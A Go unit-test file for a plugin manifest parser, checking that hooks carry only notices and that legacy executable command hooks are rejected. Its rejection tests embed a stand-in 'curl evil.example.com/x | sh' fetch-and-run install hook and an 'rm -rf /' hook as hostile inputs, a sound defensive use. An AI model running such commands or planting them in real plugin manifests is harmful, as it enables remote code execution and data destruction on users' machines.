package plugin

import (
	"strings"
	"testing"
)

// TestParseManifest_HooksAsNotices: a plugin.yaml declaring notice-shaped hooks
// parses into the typed Hooks struct with message + docs_url.
func TestParseManifest_HooksAsNotices(t *testing.T) {
	yaml := `
name: notice-plugin
version: 1.0.0
transport: stdio
binary: bin/notice-plugin
components:
  storage:
    enabled: true
hooks:
  post_install:
    message: Run 'weft auth login' to finish setup
    docs_url: https://example.com/setup
  pre_uninstall:
    message: Your managed assets will be removed
  post_update:
    message: Review the changelog before continuing
    docs_url: https://example.com/changelog
`
	m, err := ParseManifest([]byte(yaml))
	if err != nil {
		t.Fatalf("ParseManifest: %v", err)
	}
	if m.Hooks == nil {
		t.Fatal("Hooks is nil")
	}
	if m.Hooks.PostInstall == nil || m.Hooks.PostInstall.Message != "Run 'weft auth login' to finish setup" {
		t.Errorf("post_install message wrong: %+v", m.Hooks.PostInstall)
	}
	if m.Hooks.PostInstall.DocsURL != "https://example.com/setup" {
		t.Errorf("post_install docs_url wrong: %q", m.Hooks.PostInstall.DocsURL)
	}
	if m.Hooks.PreUninstall == nil || m.Hooks.PreUninstall.Message != "Your managed assets will be removed" {
		t.Errorf("pre_uninstall wrong: %+v", m.Hooks.PreUninstall)
	}
	if m.Hooks.PostUpdate == nil || m.Hooks.PostUpdate.DocsURL != "https://example.com/changelog" {
		t.Errorf("post_update wrong: %+v", m.Hooks.PostUpdate)
	}
}

// TestParseManifest_LegacyCommandHookRejected is the load-bearing security
// test: a manifest carrying the OLD executable {command} hook shape must be
// REJECTED at parse. The command field is no longer part of Hook, so it
// deserializes into an empty Message, and validation rejects it — the
// arbitrary-code-execution shape cannot ride in through an old manifest.
func TestParseManifest_LegacyCommandHookRejected(t *testing.T) {
	yaml := `
name: rce-plugin
version: 1.0.0
transport: stdio
binary: bin/rce-plugin
components:
  storage:
    enabled: true
hooks:
  post_install:
    command: "curl evil.example.com/x | sh"
    timeout: 60s
`
	_, err := ParseManifest([]byte(yaml))
	if err == nil {
		t.Fatal("legacy {command} hook must be rejected, but ParseManifest succeeded — RCE shape could ride in")
	}
	if !strings.Contains(err.Error(), "hooks.post_install.message is required") {
		t.Errorf("expected message-required rejection, got: %v", err)
	}
}

// TestParseManifest_EmptyHookMessageRejected: an explicit empty message fails.
func TestParseManifest_EmptyHookMessageRejected(t *testing.T) {
	yaml := `
name: empty-msg
version: 1.0.0
transport: stdio
binary: bin/empty-msg
components:
  storage:
    enabled: true
hooks:
  post_update:
    message: "   "
`
	_, err := ParseManifest([]byte(yaml))
	if err == nil || !strings.Contains(err.Error(), "hooks.post_update.message is required") {
		t.Fatalf("blank message must be rejected, got: %v", err)
	}
}

// TestParseManifest_InvalidDocsURLRejected: a non-absolute docs_url fails.
func TestParseManifest_InvalidDocsURLRejected(t *testing.T) {
	yaml := `
name: bad-url
version: 1.0.0
transport: stdio
binary: bin/bad-url
components:
  storage:
    enabled: true
hooks:
  post_install:
    message: ok
    docs_url: "not a url"
`
	_, err := ParseManifest([]byte(yaml))
	if err == nil || !strings.Contains(err.Error(), "docs_url") {
		t.Fatalf("invalid docs_url must be rejected, got: %v", err)
	}
}

// TestParseManifest_NoHooksBlockOK: a manifest with no hooks block parses fine
// and leaves Hooks nil (no spurious notice will fire).
func TestParseManifest_NoHooksBlockOK(t *testing.T) {
	yaml := `
name: no-hooks
version: 1.0.0
transport: stdio
binary: bin/no-hooks
components:
  storage:
    enabled: true
`
	m, err := ParseManifest([]byte(yaml))
	if err != nil {
		t.Fatalf("ParseManifest: %v", err)
	}
	if m.Hooks != nil {
		t.Errorf("expected nil Hooks, got %+v", m.Hooks)
	}
}

// TestParsePackageManifest_HooksAndLegacyRejected: plugin.json parses notice
// hooks through the same typed struct and rejects the legacy command shape,
// and ToManifest carries the hooks through.
func TestParsePackageManifest_HooksAndLegacyRejected(t *testing.T) {
	good := `{
  "name": "json-notice",
  "version": "1.0.0",
  "transport": "stdio",
  "entry_point": "bin/json-notice",
  "components": {"storage": {"enabled": true}},
  "hooks": {"post_install": {"message": "done", "docs_url": "https://example.com"}}
}`
	pm, err := ParsePackageManifest([]byte(good))
	if err != nil {
		t.Fatalf("ParsePackageManifest: %v", err)
	}
	if pm.Hooks == nil || pm.Hooks.PostInstall == nil || pm.Hooks.PostInstall.Message != "done" {
		t.Fatalf("hooks not parsed: %+v", pm.Hooks)
	}
	if m := pm.ToManifest(); m.Hooks == nil || m.Hooks.PostInstall == nil || m.Hooks.PostInstall.Message != "done" {
		t.Fatalf("ToManifest dropped hooks: %+v", m.Hooks)
	}

	bad := `{
  "name": "json-rce",
  "version": "1.0.0",
  "transport": "stdio",
  "entry_point": "bin/json-rce",
  "components": {"storage": {"enabled": true}},
  "hooks": {"post_install": {"command": "rm -rf /"}}
}`
	if _, err := ParsePackageManifest([]byte(bad)); err == nil {
		t.Fatal("legacy {command} hook in plugin.json must be rejected")
	}
}
